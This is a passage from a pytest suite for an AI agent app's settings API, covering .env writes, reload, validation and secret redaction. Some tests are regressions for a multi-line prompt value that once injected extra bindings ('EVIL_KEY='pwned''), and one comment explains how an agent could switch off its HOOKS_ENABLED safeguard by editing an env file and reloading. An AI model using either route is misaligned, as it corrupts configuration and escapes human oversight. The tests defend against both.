    # The one-line reader the service health URL rides saw 6666 before.
    assert _read_env_port(tmp_path) == 8095


def test_a_second_write_of_a_multi_line_key_lands_no_bindings(
    tmp_path: Path, monkeypatch
):
    client, _agent, token, _provider = _it38_client(
        monkeypatch, tmp_path, "API_PORT=8095\n"
    )
    first = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": _IT38_PROMPT}
    )
    assert first.status_code == 200

    second = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": "short"}
    )

    assert second.status_code == 200
    # Before the fix: API_PORT=6666 and EVIL_KEY='pwned"' here.
    assert dotenv_values(tmp_path / ".env") == {
        "API_PORT": "8095",
        "TWITCH_SYSTEM_PROMPT": "short",
    }


def test_an_unrelated_write_keeps_a_multi_line_value_whole(
    tmp_path: Path, monkeypatch, caplog
):
    # A continuation line that looks like a binding of a key a LATER request
    # writes was collapsed as a #301 duplicate: a misleading warning, and a
    # line silently cut out of the saved prompt.
    prompt = "Line one.\nLLM_MODEL=from-the-prompt\nLine three."
    client, _agent, token, _provider = _it38_client(
        monkeypatch, tmp_path, "LLM_MODEL=kept\n"
    )
    first = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": prompt}
    )
    assert first.status_code == 200
    caplog.set_level(logging.WARNING, logger="nymeria.config.env_file")

    second = client.patch("/settings", headers=_auth(token), json={"llm_model": "m2"})

    assert second.status_code == 200
    assert dotenv_values(tmp_path / ".env") == {
        "LLM_MODEL": "m2",
        "TWITCH_SYSTEM_PROMPT": prompt,
    }
    assert "duplicate" not in caplog.text


def test_reload_after_a_multi_line_write_reports_nothing_moved(
    tmp_path: Path, monkeypatch
):
    # The live export must equal what the reader decodes at the next reload:
    # escaping without decoding on export would leave backslash-n text live
    # and this reload would "change" the prompt.
    client, _agent, token, provider = _it38_client(monkeypatch, tmp_path, "")
    patched = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": _IT38_PROMPT}
    )
    assert patched.status_code == 200

    reloaded = client.post("/settings/reload", headers=_auth(token))

    assert reloaded.status_code == 200
    assert "twitch_system_prompt" not in reloaded.json()["changed"]
    assert provider.settings.twitch_system_prompt == _IT38_PROMPT


@pytest.mark.parametrize(
    "value, named",
    [
        ("sk-it38-secret\u0000x", "U+0000"),
        ("sk-it38-secret\u2028x", "U+2028"),
        ("sk-it38-secret\u0085x", "U+0085"),
        ("sk-it38-secret\x1ex", "U+001E"),
        ("C:\\sk-it38-secret dir\\", "trailing backslash"),
    ],
)
def test_patch_refuses_a_value_no_env_line_can_carry(
    tmp_path: Path, monkeypatch, caplog, value: str, named: str
):
    # NUL used to be written, then the os.environ export raised (HTTP 500)
    # with the file already holding a value that stops every later key from
    # loading at boot. Now nothing is written and the answer says why,
    # without echoing a value that may be a secret.
    client, _agent, token, _provider = _it38_client(
        monkeypatch, tmp_path, "LLM_MODEL=kept\n"
    )
    env = tmp_path / ".env"
    before = env.read_bytes()
    caplog.set_level(logging.DEBUG)

    response = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": value}
    )

    assert response.status_code == 400
    detail = response.json()["detail"]
    assert detail.startswith("Invalid value: twitch_system_prompt: ")
    assert named in detail
    assert detail.endswith("No changes were applied.")
    assert "sk-it38-secret" not in response.text
    assert "sk-it38-secret" not in caplog.text
    assert env.read_bytes() == before
    assert not [p.name for p in tmp_path.iterdir() if p.name.endswith(".tmp")]
    assert os.environ["TWITCH_SYSTEM_PROMPT"] == "booted-twitch_system_prompt"


def test_one_refused_value_rejects_the_whole_patch_key_slot_included(
    tmp_path: Path, monkeypatch
):
    # The provider-key slot is routed (not a mapped field), and every bad
    # value is named at once, the same all-or-nothing rule as the unknown-key
    # and invalid-value refusals.
    client, _agent, token, _provider = _it38_client(
        monkeypatch, tmp_path, "LLM_MODEL=kept\n"
    )
    env = tmp_path / ".env"
    before = env.read_bytes()

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={
            "llm_model": "new-model",
            "twitch_system_prompt": "fine\nmulti-line",
            "llm_api_key": "sk-it38-secret\u2028x",
            "tts_voice": "bad\u0000voice",
        },
    )

    assert response.status_code == 400
    detail = response.json()["detail"]
    assert detail.startswith("Invalid values: ")
    assert "llm_api_key: " in detail and "tts_voice: " in detail
    assert "twitch_system_prompt" not in detail and "llm_model" not in detail
    assert "sk-it38-secret" not in response.text
    assert env.read_bytes() == before
    assert os.environ["LLM_MODEL"] == "booted-llm_model"
    assert os.environ["ANTHROPIC_DIRECT_API_KEY"] == "booted-anthropic_direct_api_key"


def test_settings_set_with_an_uncarriable_value_is_a_command_error(
    tmp_path: Path, monkeypatch
):
    # The slash-command door (a human, or an agent turn) shares the applier;
    # the refusal reaches the caller as the 400 text, never a stack trace.
    from nymeria.core.command_service import (
        CommandBackendClient,
        CommandContext,
        CommandService,
        _CommandBackendUser,
    )

    env = tmp_path / ".env"
    env.write_text("LLM_MODEL=kept\n", encoding="utf-8")
    monkeypatch.setenv("TWITCH_SYSTEM_PROMPT", "booted")
    before = env.read_bytes()
    provider = FakeSettingsProvider(FakeSettings(project_root=tmp_path, data_dir=tmp_path))
    backend = CommandBackendClient(
        FakeAgent(tmp_path),
        user=_CommandBackendUser(id="admin", role="admin"),
        settings_fn=provider,
    )
    ctx = CommandContext(
        user_id="admin", thread_id=None, actor="user", surface="cli", is_admin=True
    )

    result = asyncio.run(
        CommandService().execute(
            ctx, "/settings set twitch_system_prompt it38\u0000value", api=backend
        )
    )

    assert result.success is False
    assert "Invalid value: twitch_system_prompt: " in result.markdown
    assert "No changes were applied." in result.markdown
    assert env.read_bytes() == before
    assert os.environ["TWITCH_SYSTEM_PROMPT"] == "booted"


# -- #302: POST /settings/reload ------------------------------------------
#
# A running process is authoritative: the env files are read once at boot and
# never consulted again, so an out-of-band edit does nothing until something
# asks for it. This is that ask, and the asking is the point. Previously an
# edit applied by accident, partially, on whatever unrelated request happened
# to clear the settings cache next.


def _settle(provider: FakeSettingsProvider) -> None:
    """Bring the fake settings in line with the ambient environment first.

    `FakeSettingsProvider.cache_clear` re-derives its fields from `os.environ`,
    so on a developer machine that exports e.g. OPENAI_API_KEY the FIRST clear
    reads as a change even when nothing moved. Settling makes a reload's
    reported diff describe the file edit under test and nothing about whoever
    is running the suite. Only these tests need it: every other test here
    asserts on `updated`, which comes from the request rather than a diff.
    """
    provider.cache_clear()


def test_reload_applies_a_file_edit_and_names_what_moved(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("LLM_MODEL=booted\n", encoding="utf-8")
    monkeypatch.setenv("LLM_MODEL", "booted")
    client, agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text("LLM_MODEL=edited-by-hand\n", encoding="utf-8")

    response = client.post("/settings/reload", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["changed"] == ["llm_model"]
    assert body["restart_required"] is False
    assert provider.settings.llm_model == "edited-by-hand"
    # Re-bound, not merely re-read: the agent must not keep serving the old one.
    assert agent.settings.llm_model == "edited-by-hand"
    # An LLM field moved, so the compiled graph is rebuilt for it. The half the
    # old implicit path never did, which is why it applied to the settings
    # object while every turn kept running the booted model.
    assert agent.graph_rebuilds == ["sync", "async"]


def test_reload_does_not_rebuild_the_graph_for_a_non_graph_field(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("TTS_PROVIDER=none\n", encoding="utf-8")
    monkeypatch.setenv("TTS_PROVIDER", "none")
    client, agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text("TTS_PROVIDER=openai\n", encoding="utf-8")

    response = client.post("/settings/reload", headers=_auth(token))

    assert response.json()["changed"] == ["tts_provider"]
    assert agent.graph_rebuilds == []


def test_reload_reports_a_restart_for_boot_captured_keys(
    tmp_path: Path,
    monkeypatch,
):
    # The honesty half. These keys are captured by subsystems at startup (the
    # event bus, the checkpointer, the ticker), so the value is live in Settings
    # and dead everywhere that matters until a restart. Saying nothing here
    # would be the same half-applied lie the implicit path told.
    (tmp_path / ".env").write_text("EMBEDDING_PROVIDER=openai\n", encoding="utf-8")
    monkeypatch.setenv("EMBEDDING_PROVIDER", "openai")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text("EMBEDDING_PROVIDER=cohere\n", encoding="utf-8")

    body = client.post("/settings/reload", headers=_auth(token)).json()

    assert "embedding_provider" in body["changed"]
    assert body["restart_required"] is True
    assert "/restart api" in body["message"]


def test_reload_names_a_changed_secret_without_echoing_it(
    tmp_path: Path,
    monkeypatch,
):
    # This reads a file holding provider credentials and the vault key, so the
    # response is field names only. A reload that reported values would put a
    # rotated API key into every command transcript that ran it.
    secret = "sk-rotated-secret-value"
    (tmp_path / ".env").write_text("OPENAI_API_KEY=sk-old\n", encoding="utf-8")
    monkeypatch.setenv("OPENAI_API_KEY", "sk-old")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text(f"OPENAI_API_KEY={secret}\n", encoding="utf-8")

    response = client.post("/settings/reload", headers=_auth(token))

    assert "openai_api_key" in response.json()["changed"]
    assert secret not in response.text


def test_reload_with_nothing_changed_says_so_and_rebuilds_nothing(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("LLM_MODEL=booted\n", encoding="utf-8")
    monkeypatch.setenv("LLM_MODEL", "booted")
    client, agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)

    body = client.post("/settings/reload", headers=_auth(token)).json()

    assert body["changed"] == []
    assert body["restart_required"] is False
    assert agent.graph_rebuilds == []


def test_reload_survives_an_env_file_it_cannot_decode(
    tmp_path: Path,
    monkeypatch,
):
    # A non-UTF-8 byte in a password must not turn a reload into a 500; the
    # readable files still apply.
    (tmp_path / ".env").write_bytes(b"LLM_MODEL=\xff\xfe-not-utf8\n")
    (tmp_path / "config.env").write_text("LLM_MODEL=from-readable\n", encoding="utf-8")
    monkeypatch.setenv("LLM_MODEL", "booted")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)

    response = client.post("/settings/reload", headers=_auth(token))

    assert response.status_code == 200
    assert provider.settings.llm_model == "from-readable"


def test_reload_rolls_the_environment_back_when_a_file_value_is_invalid(
    tmp_path: Path,
    monkeypatch,
):
    # The reload is TRANSACTIONAL, and this is why. A reload cannot validate
    # before it applies (it does not know what the file says until the file is
    # in os.environ), so a single out-of-range value would otherwise leave a
    # process that can no longer build its own Settings: every get_settings()
    # raises, including the one behind the auth dependency, so the API 500s on
    # everything and neither this endpoint nor /restart api can be reached to
    # undo it. One bad character in a hand-edited file, deployment down.
    (tmp_path / ".env").write_text("LLM_MODEL=booted\n", encoding="utf-8")
    monkeypatch.setenv("LLM_MODEL", "booted")
    monkeypatch.delenv("TWITCH_BUFFER_SIZE", raising=False)
    client, agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text(
        "LLM_MODEL=edited-by-hand\nTWITCH_BUFFER_SIZE=10\n", encoding="utf-8"
    )

    response = client.post("/settings/reload", headers=_auth(token))

    assert response.status_code == 400
    assert "twitch_buffer_size" in response.json()["detail"].lower()
    # Nothing applied: not the invalid key and not the VALID one beside it.
    assert "TWITCH_BUFFER_SIZE" not in os.environ
    assert os.environ["LLM_MODEL"] == "booted"
    assert provider.settings.llm_model == "booted"
    # The agent was never re-bound and its graph never rebuilt: a rolled-back
    # reload leaves no half-applied state behind it either.
    assert agent.settings is None
    assert agent.graph_rebuilds == []
    # And the process still works, which is the whole point.
    assert client.get("/settings/env", headers=_auth(token)).status_code == 200
    assert client.post("/settings/reload", headers=_auth(token)).status_code == 400


def test_reload_refuses_to_move_a_gate_setting_for_an_agent_caller(
    tmp_path: Path,
    monkeypatch,
):
    # #157 says a non-human caller cannot write the gating master switches, and
    # `/settings set hooks_enabled false` enforces it. Env files are outside the
    # file-tool secrets denylist, so an agent can write HOOKS_ENABLED=false to
    # one; without this gate, reloading applies it and the block is a formality.
    # The refusal is whole-reload, and it reverts: the harmless key beside it
    # must not land either.
    (tmp_path / ".env").write_text(
        "HOOKS_ENABLED=true\nLLM_MODEL=booted\n", encoding="utf-8"
    )
    monkeypatch.setenv("HOOKS_ENABLED", "true")
    monkeypatch.setenv("LLM_MODEL", "booted")
    client, agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text(
        "HOOKS_ENABLED=false\nLLM_MODEL=edited-by-agent\n", encoding="utf-8"
    )

    refused = client.post(
        "/settings/reload?gate_agent_writes=true", headers=_auth(token)
    )

    assert refused.status_code == 403
    assert "hooks_enabled" in refused.json()["detail"]
    assert provider.settings.hooks_enabled is True
    assert provider.settings.llm_model == "booted"
    assert os.environ["HOOKS_ENABLED"] == "true"

    # The same file, reloaded by a human, applies: the gate is about WHO asked,
    # not about the file.
    allowed = client.post("/settings/reload", headers=_auth(token))

    assert allowed.status_code == 200
    assert provider.settings.hooks_enabled is False
    assert provider.settings.llm_model == "edited-by-agent"


def test_reload_gate_lets_an_agent_change_ordinary_settings(
    tmp_path: Path,
    monkeypatch,
):
    # The gate is the #157 carve-out, not a ban on agents reloading: asking the
    # assistant to pick up a config edit is the ordinary way this gets used, so
    # only the blocked register refuses.
    (tmp_path / ".env").write_text("LLM_MODEL=booted\n", encoding="utf-8")
    monkeypatch.setenv("LLM_MODEL", "booted")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text("LLM_MODEL=edited-by-agent\n", encoding="utf-8")

    response = client.post(
        "/settings/reload?gate_agent_writes=true", headers=_auth(token)
    )

    assert response.status_code == 200
    assert response.json()["changed"] == ["llm_model"]
    assert provider.settings.llm_model == "edited-by-agent"


def test_reload_says_restart_for_a_field_no_settings_write_can_reach(
    tmp_path: Path,
    monkeypatch,
):
    # `_RESTART_REQUIRED_KEYS` was curated for the keys a PATCH can write. A
    # reload can move any Settings field at all, including ones deliberately
    # absent from the writable surface (api_port, database_backend, CORS), and
    # nothing was ever built to hot-apply those. Reporting restart_required
    # false for them would be the same half-applied lie #302 exists to end.
    (tmp_path / ".env").write_text("API_PORT=8000\n", encoding="utf-8")
    monkeypatch.setenv("API_PORT", "8000")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)
    _settle(provider)
    (tmp_path / ".env").write_text("API_PORT=8123\n", encoding="utf-8")

    body = client.post("/settings/reload", headers=_auth(token)).json()

    assert "api_port" in body["changed"]
    assert "api_port" not in server_settings_env_mapping()
    assert body["restart_required"] is True


def test_reload_is_admin_only(tmp_path: Path, monkeypatch):
    # Same gate as PATCH /settings: this applies whatever the file now says,
    # provider credentials included.
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = agent.accounts_repo.issue_token("alice")

    response = client.post("/settings/reload", headers=_auth(user_token))

    assert response.status_code == 403


def test_patch_settings_updates_existing_config_env_for_packaged_runtime(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / "config.env").write_text(
        "LLM_MODEL=old-model\nTTS_PROVIDER=none\n",
        encoding="utf-8",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_model": "new-model"},
    )

    assert response.status_code == 200
    config = (tmp_path / "config.env").read_text(encoding="utf-8")
    assert "LLM_MODEL=new-model" in config
    assert not (tmp_path / ".env").exists()


def test_patch_settings_hot_reloads_fallback_models(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("LLM_FALLBACK_MODELS=old-model\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_fallback_models": FALLBACK_CHAIN},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["llm_fallback_models"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert f"LLM_FALLBACK_MODELS={FALLBACK_CHAIN}" in env_text
    assert os.environ["LLM_FALLBACK_MODELS"] == FALLBACK_CHAIN
    assert provider.cache_clear_count == 1
    assert agent.settings.llm_fallback_models == FALLBACK_CHAIN
    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_hot_reloads_compact_token_threshold(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text(
        "COMPACT_THRESHOLD_MODE=percentage\nCOMPACT_THRESHOLD_TOKENS=100000\n",
        encoding="utf-8",
    )
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={
            "compact_threshold_mode": "tokens",
            "compact_threshold_tokens": 250000,
            "compact_threshold": 0.5,
        },
    )

    assert response.status_code == 200
    assert response.json()["updated"] == [
        "compact_threshold",
        "compact_threshold_mode",
        "compact_threshold_tokens",
    ]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "COMPACT_THRESHOLD_MODE=tokens" in env_text
    assert "COMPACT_THRESHOLD_TOKENS=250000" in env_text
    assert "COMPACT_THRESHOLD=0.5" in env_text
    assert os.environ["COMPACT_THRESHOLD_MODE"] == "tokens"
    assert os.environ["COMPACT_THRESHOLD_TOKENS"] == "250000"
    assert provider.cache_clear_count == 1
    assert agent.settings.compact_threshold_mode == "tokens"
    assert agent.settings.compact_threshold_tokens == 250000
    assert agent.settings.compact_threshold == 0.5
    assert agent.graph_rebuilds == []


def test_get_settings_reports_the_reclaim_interval(tmp_path: Path, monkeypatch):
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_fallback_reclaim_interval_seconds=900,
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    body = client.get("/settings", headers=_auth(token)).json()

    assert body["llm_fallback_reclaim_interval_seconds"] == 900


@pytest.mark.parametrize("value", [0, 1800, 86400])
def test_patch_settings_reclaim_interval_round_trips_without_a_rebuild(
    tmp_path: Path, monkeypatch, value: int
):
    # Read per turn start (#439), never baked into a graph: no rebuild.
    (tmp_path / ".env").write_text("LLM_MODEL=m\n", encoding="utf-8")
    client, agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_fallback_reclaim_interval_seconds": value},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["llm_fallback_reclaim_interval_seconds"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert f"LLM_FALLBACK_RECLAIM_INTERVAL_SECONDS={value}" in env_text
    assert agent.settings.llm_fallback_reclaim_interval_seconds == value
    assert client.get("/settings", headers=_auth(token)).json()[
        "llm_fallback_reclaim_interval_seconds"
    ] == value
    assert agent.graph_rebuilds == []


@pytest.mark.parametrize("value", [-1, 86401, "soon"])
def test_patch_settings_rejects_an_out_of_range_reclaim_interval(
    tmp_path: Path, monkeypatch, value: Any
):
    (tmp_path / ".env").write_text("LLM_MODEL=m\n", encoding="utf-8")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_fallback_reclaim_interval_seconds": value},
    )

    assert response.status_code == 422
    assert (tmp_path / ".env").read_text(encoding="utf-8") == "LLM_MODEL=m\n"
    assert provider.cache_clear_count == 0
    assert provider.settings.llm_fallback_reclaim_interval_seconds == 600


def test_real_settings_reclaim_interval_default_bounds_and_env(monkeypatch):
    from pydantic import ValidationError

    from nymeria.config.settings import Settings

    monkeypatch.delenv("LLM_FALLBACK_RECLAIM_INTERVAL_SECONDS", raising=False)
    assert Settings().llm_fallback_reclaim_interval_seconds == 600
    monkeypatch.setenv("LLM_FALLBACK_RECLAIM_INTERVAL_SECONDS", "0")
    assert Settings().llm_fallback_reclaim_interval_seconds == 0
    monkeypatch.setenv("LLM_FALLBACK_RECLAIM_INTERVAL_SECONDS", "86401")
    with pytest.raises(ValidationError):
        Settings()


_IDLE_COMPACT_PATCH = {
    "idle_compact_enabled": True,
    "idle_compact_after_seconds": 900,
    "idle_compact_min_mode": "percentage",
    "idle_compact_min_tokens": 150_000,
    "idle_compact_min_pct": 60,
    "idle_compact_cache_aware": True,
}


def test_patch_settings_idle_compaction_round_trips_without_a_rebuild(
    tmp_path: Path, monkeypatch
):
    # Read by the sweep per candidate, never baked into a graph: no rebuild.
    (tmp_path / ".env").write_text("LLM_MODEL=m\n", encoding="utf-8")
    client, agent, token, _provider = _client(monkeypatch, tmp_path)

    before = client.get("/settings", headers=_auth(token)).json()
    assert {key: before[key] for key in _IDLE_COMPACT_PATCH} == {
        "idle_compact_enabled": False,
        "idle_compact_after_seconds": 210,
        "idle_compact_min_mode": "tokens",
        "idle_compact_min_tokens": 100_000,
        "idle_compact_min_pct": 85,
        "idle_compact_cache_aware": False,
    }

    response = client.patch(
        "/settings", headers=_auth(token), json=_IDLE_COMPACT_PATCH
    )

    assert response.status_code == 200
    assert sorted(response.json()["updated"]) == sorted(_IDLE_COMPACT_PATCH)
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    for line in (
        "IDLE_COMPACT_ENABLED=true",
        "IDLE_COMPACT_AFTER_SECONDS=900",
        "IDLE_COMPACT_MIN_MODE=percentage",
        "IDLE_COMPACT_MIN_TOKENS=150000",
        "IDLE_COMPACT_MIN_PCT=60",
        "IDLE_COMPACT_CACHE_AWARE=true",
    ):
        assert line in env_text
    after = client.get("/settings", headers=_auth(token)).json()
    assert {key: after[key] for key in _IDLE_COMPACT_PATCH} == _IDLE_COMPACT_PATCH
    assert agent.settings.idle_compact_cache_aware is True
    assert agent.graph_rebuilds == []


@pytest.mark.parametrize(
    "bad",
    [
        {"idle_compact_after_seconds": 29},
        {"idle_compact_after_seconds": 3601},
        {"idle_compact_min_mode": "ratio"},
        {"idle_compact_min_tokens": 999},
        {"idle_compact_min_tokens": 2_000_001},
        {"idle_compact_min_pct": 9},
        {"idle_compact_min_pct": 101},
    ],
)
def test_patch_settings_rejects_out_of_range_idle_compaction(
    tmp_path: Path, monkeypatch, bad: dict
):
    (tmp_path / ".env").write_text("LLM_MODEL=m\n", encoding="utf-8")
    client, _agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch("/settings", headers=_auth(token), json=bad)

    assert response.status_code == 422
    assert (tmp_path / ".env").read_text(encoding="utf-8") == "LLM_MODEL=m\n"
    assert provider.cache_clear_count == 0


def test_patch_settings_from_an_older_client_drops_the_proactive_names(
    tmp_path: Path, monkeypatch
):
    """Released desktop builds and the previous web bundle send the three
    `compact_proactive_*` keys on every model-tab save. They were renamed
    (2026-12-11), not aliased: the keys are dropped so that client's save
    still applies, and its values never reach the renamed settings."""
    (tmp_path / ".env").write_text("LLM_MODEL=old-model\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={
            "llm_model": "new-model",
            "compact_proactive_enabled": True,
            "compact_proactive_idle_seconds": 45,
            "compact_proactive_min_pct": 20,
        },
    )

    assert response.status_code == 200, response.text
    assert response.json()["updated"] == ["llm_model"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "LLM_MODEL=new-model" in env_text
    assert "COMPACT_PROACTIVE" not in env_text
    assert "IDLE_COMPACT" not in env_text
    after = client.get("/settings", headers=_auth(token)).json()
    assert after["idle_compact_enabled"] is False
    assert after["idle_compact_after_seconds"] == 210
    assert after["idle_compact_min_pct"] == 85


def test_real_settings_idle_compaction_defaults_bounds_and_env(monkeypatch):
    from pydantic import ValidationError

    from nymeria.config.settings import Settings

    for name in (
        "IDLE_COMPACT_ENABLED", "IDLE_COMPACT_AFTER_SECONDS", "IDLE_COMPACT_MIN_MODE",
        "IDLE_COMPACT_MIN_TOKENS", "IDLE_COMPACT_MIN_PCT", "IDLE_COMPACT_CACHE_AWARE",
    ):
        monkeypatch.delenv(name, raising=False)
    settings = Settings()
    assert settings.idle_compact_enabled is False  # opt-in
    assert settings.idle_compact_after_seconds == 210
    assert settings.idle_compact_min_mode == "tokens"
    assert settings.idle_compact_min_tokens == 100_000
    assert settings.idle_compact_min_pct == 85
    assert settings.idle_compact_cache_aware is False  # experimental, opt-in

    monkeypatch.setenv("IDLE_COMPACT_ENABLED", "true")
    monkeypatch.setenv("IDLE_COMPACT_MIN_MODE", "percentage")
    monkeypatch.setenv("IDLE_COMPACT_CACHE_AWARE", "true")
    settings = Settings()
    assert settings.idle_compact_enabled is True
    assert settings.idle_compact_min_mode == "percentage"
    assert settings.idle_compact_cache_aware is True

    monkeypatch.setenv("IDLE_COMPACT_AFTER_SECONDS", "3601")
    with pytest.raises(ValidationError):
        Settings()


@pytest.mark.parametrize(
    ("field", "env_name"),
    [
        ("global_memory_char_limit", "GLOBAL_MEMORY_CHAR_LIMIT"),
        ("thread_memory_char_limit", "THREAD_MEMORY_CHAR_LIMIT"),
        ("team_memory_char_limit", "TEAM_MEMORY_CHAR_LIMIT"),
    ],
)
def test_patch_settings_hot_reloads_each_memory_budget_on_its_own(
    tmp_path: Path,
    monkeypatch,
    field: str,
    env_name: str,
):
    (tmp_path / ".env").write_text(f"{env_name}=8000\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)
    budgets = ("global_memory_char_limit", "thread_memory_char_limit", "team_memory_char_limit")
    served = client.get("/settings", headers=_auth(token)).json()
    before = {name: served[name] for name in budgets}
    assert before == {
        "global_memory_char_limit": 22_000,
        "thread_memory_char_limit": 42_000,
        "team_memory_char_limit": 32_000,
    }

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={field: 12000},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == [field]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert f"{env_name}=12000" in env_text
    assert os.environ[env_name] == "12000"
    assert provider.cache_clear_count == 1
    assert agent.graph_rebuilds == []
    # Only the named budget moved; the other two keep their values.
    assert getattr(agent.settings, field) == 12000
    served = client.get("/settings", headers=_auth(token)).json()
    assert {name: served[name] for name in budgets} == {**before, field: 12000}


def test_patch_settings_from_an_older_client_drops_the_shared_memory_limit(
    tmp_path: Path,
    monkeypatch,
):
    """Released clients send `memory_char_limit` with their memory and
    onboarding saves. It split into three budgets (2026-12-14): the key is
    dropped so the rest of that save applies, and its number reaches none of
    the three."""
    (tmp_path / ".env").write_text("MEMORY_MAX_ENTRIES=100\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"memory_char_limit": 12000, "memory_max_entries": 250},
    )

    assert response.status_code == 200, response.text
    assert response.json()["updated"] == ["memory_max_entries"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "MEMORY_MAX_ENTRIES=250" in env_text
    assert "MEMORY_CHAR_LIMIT" not in env_text
    served = client.get("/settings", headers=_auth(token)).json()
    assert "memory_char_limit" not in served
    assert served["global_memory_char_limit"] == 22_000
    assert served["thread_memory_char_limit"] == 42_000
    assert served["team_memory_char_limit"] == 32_000


def test_patch_settings_hot_reloads_sequential_tool_execution(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("SEQUENTIAL_TOOL_EXECUTION=false\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"sequential_tool_execution": True},
    )

    assert response.status_code == 200
    assert "sequential_tool_execution" in response.json()["updated"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "SEQUENTIAL_TOOL_EXECUTION=true" in env_text
    assert provider.cache_clear_count == 1
    assert agent.settings.sequential_tool_execution is True
    # Read at runtime from config per turn, NOT baked into the graph at build:
    # a PATCH must not trigger a graph rebuild.
    assert agent.graph_rebuilds == []


def test_patch_settings_updates_hooks_enabled_master_switch(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("HOOKS_ENABLED=true\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"hooks_enabled": False},
    )

    assert response.status_code == 200
    assert "hooks_enabled" in response.json()["updated"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "HOOKS_ENABLED=false" in env_text
    assert agent.settings.hooks_enabled is False
    # Hooks resolve per turn, so flipping the master switch is not a graph rebuild.
    assert agent.graph_rebuilds == []


def test_patch_settings_can_clear_local_llm_context_overrides(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text(
        "LLM_CONTEXT_LENGTH=64000\nLLM_OLLAMA_NUM_CTX=32000\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("LLM_CONTEXT_LENGTH", "64000")
    monkeypatch.setenv("LLM_OLLAMA_NUM_CTX", "32000")
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_context_length=64000,
        llm_ollama_num_ctx=32000,
    )
    client, agent, token, provider = _client(
        monkeypatch,
        tmp_path,
        settings=settings,
    )

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_context_length": None, "llm_ollama_num_ctx": None},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["llm_context_length", "llm_ollama_num_ctx"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "LLM_CONTEXT_LENGTH=" in env_text
    assert "LLM_OLLAMA_NUM_CTX=" in env_text
    assert os.environ["LLM_CONTEXT_LENGTH"] == ""
    assert os.environ["LLM_OLLAMA_NUM_CTX"] == ""
    assert provider.cache_clear_count == 1
    assert agent.settings.llm_context_length is None
    assert agent.settings.llm_ollama_num_ctx is None
